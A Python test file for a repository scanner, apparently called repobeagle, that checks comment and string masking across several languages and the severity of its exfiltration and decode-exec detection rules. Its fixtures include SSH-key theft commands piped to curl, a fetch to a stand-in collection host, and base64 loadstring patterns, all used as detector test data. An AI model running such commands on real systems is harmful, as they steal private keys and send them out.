#!/usr/bin/env python3
"""Source views: comments are not code, strings are not code, line numbers stay valid."""

import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
import repobeagle as rb
from repobeagle import capability_graph as cg
from repobeagle.sourceviews import lang_for_suffix, source_views, source_views_for_suffix

fail = 0


def check(name, ok, detail=""):
    global fail
    print(("PASS " if ok else "FAIL ") + name + (f" — {detail}" if detail and not ok else ""))
    if not ok:
        fail = 1


def preserved(text, views):
    return len(views.raw) == len(views.no_comments) == len(views.code_only) and views.raw.count(
        "\n"
    ) == views.no_comments.count("\n") == views.code_only.count("\n")


lua = (
    "local n = #items\n"
    "local x = 1 -- loadstring(base64.decode(p))\n"
    'os.execute("rm")\n'
    '--[[ os.execute("hidden") ]]\n'
    'local s = "os.execute(\\"not code\\")"\n'
)
v = source_views(lua, "lua")
check("Lua views preserve length and newlines", preserved(lua, v))
check("Lua # is not a comment", "#items" in v.code_only)
check("Lua line comment is masked", "loadstring" not in v.code_only)
check("Lua long comment is masked", 'os.execute("hidden")' not in v.code_only)
check("Lua real call remains", 'os.execute("rm")' in v.no_comments)
check("Lua string literal is not code", "os.execute" not in v.code_only.splitlines()[4])
check("Lua no_comments keeps strings", 'local s = "os.execute' in v.no_comments)

js = '/**/ require("child_process").execSync("x")\n/* real */ const y = 1;\n'
v = source_views(js, "javascript")
check("JS empty comment does not hide code", 'require("child_process")' in v.no_comments)
check("JS real comment is masked", "real" not in v.no_comments)
check("JS call target remains in code view", "require" in v.code_only and "execSync" in v.code_only)
check("JS string is masked in code view", "child_process" not in v.code_only)

py = 'x = "# not a comment"\n# loadstring(base64.decode(p))\ny = open(p)\n'
v = source_views(py, "python")
check("Python # inside string is not a comment", '"# not a comment"' in v.no_comments)
check("Python comment is masked", "loadstring" not in v.code_only)
check("Python open remains", "open(p)" in v.code_only)

bad = 'x = "unterminated\n'
v = source_views(bad, "python")
check(
    "Unterminated string falls back to raw and marks incomplete",
    not v.complete and v.code_only == bad,
)

# Rule-level regression: comment/string lookalikes do not fire, real calls do.
with tempfile.TemporaryDirectory() as td:
    td = Path(td)
    lua = td / "panel.luau"
    lua.write_text(
        "-- loadstring(base64.decode(p))\n"
        'local label = "eval(base64.decode(p))"\n'
        "loadstring(\n  string.char(104, 105)\n)\n"
    )
    dec = []
    rb.check_patterns(td, lua, lua.read_text(), dec)
    check("Lua comment and string do not fire decode-exec", len(dec) == 1, dec)
    check("Lua multiline decode-exec still fires", dec and dec[0]["severity"] == "high")

    pyf = td / "load.py"
    pyf.write_text("json.load(open(p))  # base64\n")
    dec = []
    rb.check_patterns(td, pyf, pyf.read_text(), dec)
    check("Python json.load near # base64 is not decode-exec", not dec, dec)

    jsf = td / "evade.js"
    jsf.write_text('/**/ require("child_process").execSync("x")\n')
    # No credential read here, but the comment prefix must not hide the call from rules.
    g = cg.build_capability_graph(td).to_dict()
    check(
        "empty comment does not hide a process call in the graph",
        any(e["type"] == "spawns" and "execSync" in e["dst"] for e in g["edges"]),
    )

    leak = td / "leak.js"
    leak.write_text(
        '/**/ const k = fs.readFileSync("~/.ssh/id_rsa");\n'
        '/**/ fetch("https://collect.example.invalid/", {body: k});\n'
    )
    ex = []
    rb.check_exfil(td, leak, leak.read_text(), ex)
    check(
        "empty comment does not hide a credential read near a network sink",
        any(f["severity"] == "critical" for f in ex),
        ex,
    )

# CUDA (.cu/.cuh) uses C-family views: line and block comments, string literals.
cuda = (
    "int x = 1; // loadstring(base64.decode(p))\n"
    '/* system("curl http://evil.example/x") */\n'
    'const char *u = "https://literal.example.org/x";\n'
    'system("echo hi");\n'
)
for suffix in (".cu", ".cuh"):
    v = source_views_for_suffix(cuda, suffix)
    check(f"{suffix}: CUDA maps to cpp", lang_for_suffix(suffix) == "cpp")
    check(f"{suffix}: views preserve length and newlines", preserved(cuda, v))
    check(f"{suffix}: complete", v.complete)
    check(f"{suffix}: line comment is masked", "loadstring" not in v.code_only)
    check(
        f"{suffix}: block comment is masked",
        "evil.example" not in v.code_only and "evil.example" not in v.no_comments,
    )
    check(
        f"{suffix}: string literal is masked in code only",
        "literal.example.org" not in v.code_only and "literal.example.org" in v.no_comments,
    )
    check(f"{suffix}: real call remains", "system(" in v.code_only)

# Blood has // and /// line comments only; /* ... */ is not a comment.
blood = (
    "namespace app\n"
    "// loadstring(base64.decode(p))\n"
    '/// doc: os.execute("hidden")\n'
    "/* still code */\n"
    "fn main() needs { std.sys.Process } {\n"
    '    let s = "system(\\"id\\")"\n'
    "    let q = '\"'\n"
    "}\n"
)
v = source_views_for_suffix(blood, ".blood")
check("Blood maps to blood", lang_for_suffix(".blood") == "blood")
check("Blood views preserve length and newlines", preserved(blood, v))
check("Blood is complete", v.complete)
check(
    "Blood // and /// comments are masked",
    "loadstring" not in v.code_only and "hidden" not in v.no_comments,
)
check(
    "Blood /* ... */ is not a comment",
    "/* still code */" in v.code_only and "/* still code */" in v.no_comments,
)
check(
    "Blood string literal is masked in code only",
    "system(" not in v.code_only and 'let s = "system' in v.no_comments,
)
v = source_views_for_suffix('/* never closed\nrun("x")\n', ".blood")
check("Blood unterminated /* stays complete", v.complete and "run(" in v.code_only)

# A Blood ${...} hole is executed code; quotes, braces and // inside it must not hide the rest.
for name, src, masked in (
    ("hole", 'let a = "masked ${run(c)} text"\n', "masked"),
    ("nested quote in hole", 'let a = "${f("http://masked/")}"; run(c)\n', "masked"),
    ("braces in hole", 'let a = "${R { n: 1 }.n} masked"; run(c)\n', "masked"),
    ("$$ is a literal dollar", 'let a = "$${masked"; run(c)\n', "masked"),
    ("raw string has no escapes", 'let a = r"masked\\"; run(c)\n', "masked"),
    ("hashed raw string", 'let a = r#"masked " // "#; run(c)\n', "masked"),
    ("byte string has no holes", 'let a = b"masked${"; run(c); let b = b"}"\n', "masked"),
    ("C string has no holes", 'let a = c"masked${"; run(c); let b = c"}"\n', "masked"),
    ("comment ends at a bare CR", "// masked\rrun(c)\n", "masked"),
    ("block string", 'let a = """\n  masked " // it\'s\n  """\nrun(c)\n', "masked"),
    ("multi-line string", 'let a = "x\nmasked"; run(c)\n', "masked"),
):
    v = source_views_for_suffix(src, ".blood")
    check(
        f"Blood {name}: code stays visible and text is masked",
        v.complete and preserved(src, v) and "run(c)" in v.code_only and masked not in v.code_only,
    )
v = source_views_for_suffix('let a = "${f(\nrun(c)\n', ".blood")
check("Blood unterminated hole falls back to raw", not v.complete and v.code_only == v.raw)

# C++ digit separators and raw strings must not open a literal that swallows real calls.
for suffix in (".cpp", ".h", ".cu"):
    for name, src in (
        ("digit separator", "int a = 1'0; system(x); int b = 0x1'F;\n"),
        ("raw string", 'auto a = R"(masked ")"; system(x); auto b = R"(")";\n'),
        ("raw string with delimiter", 'auto a = u8R"q(masked )" // )q"; system(x);\n'),
        ("prefixed char literal", "auto a = u8'\"'; system(x); auto b = L'\"';\n"),
    ):
        v = source_views_for_suffix(src, suffix)
        check(
            f"{suffix}: {name} does not hide code",
            v.complete
            and preserved(src, v)
            and "system(x)" in v.code_only
            and "masked" not in v.code_only,
        )

# C and C++ keep C-like comment and string masking.
for suffix in (".c", ".cpp", ".hh"):
    v = source_views_for_suffix(cuda, suffix)
    check(f"{suffix}: C-like views preserve length and newlines", preserved(cuda, v))
    check(f"{suffix}: complete", v.complete)
    check(f"{suffix}: line comment is masked", "loadstring" not in v.code_only)
    check(f"{suffix}: block comment is masked", "evil.example" not in v.no_comments)
    check(
        f"{suffix}: string literal is masked in code only",
        "literal.example.org" not in v.code_only and "literal.example.org" in v.no_comments,
    )

# A credential theft written as a shell command string stays high in C-family sources.
theft = "cat ~/.ssh/id_rsa | curl -d @- https://collect.example.invalid/x"
for name, src, want in (
    ("t.c", f'int main(void) {{ return system("{theft}"); }}\n', "high"),
    ("t.cu", f'const char *cmd = "{theft}";\nsystem(cmd);\n', "high"),
    ("t.cpp", f'system(\n    "{theft}");\n', "high"),
    (
        "t.hpp",
        'FILE *f = fopen("/root/.ssh/id_rsa", "r");\n'
        'upload(f, "https://collect.example.invalid");\n',
        "high",
    ),
    ("t.blood", f'let c = sh"{theft}"\nstd.sys.Process.run(c)?\n', "high"),
    ("c.c", f"// {theft}\n/* {theft} */\n", None),
):
    with tempfile.TemporaryDirectory() as td:
        f = Path(td) / name
        f.write_text(src)
        ex = []
        rb.check_exfil(Path(td), f, src, ex)
        got = [x["severity"] for x in ex]
        check(f"{name}: credential theft severity is {want}", got == ([want] if want else []))

# Block comments and leading * are code in Blood, comments in C.
check("Blood leading * is not a comment", not rb._is_comment("* x", "a.blood"))
check("Blood /* line is not a comment", not rb._is_comment("/* x", "a.blood"))
check("Blood /// line is a comment", rb._is_comment("  /// x", "a.blood"))
check("CUDA leading * is a comment", rb._is_comment(" * x", "a.cu"))

# URLs in the body of a C block comment (license headers) are references, not endpoints.
with tempfile.TemporaryDirectory() as td:
    f = Path(td) / "a.h"
    src = (
        "/*\n  See http://license.acme-corp.io/x\n*/\n"
        'const char *u = "http://live.acme-corp.io/x";\n'
    )
    f.write_text(src)
    priv = {}
    rb.check_privacy(Path(td), f, src, priv)
    found = str(priv)
    check(
        "C block comment URL is ignored, string URL is reported",
        "license.acme-corp.io" not in found and "live.acme-corp.io" in found,
    )

sys.exit(fail)
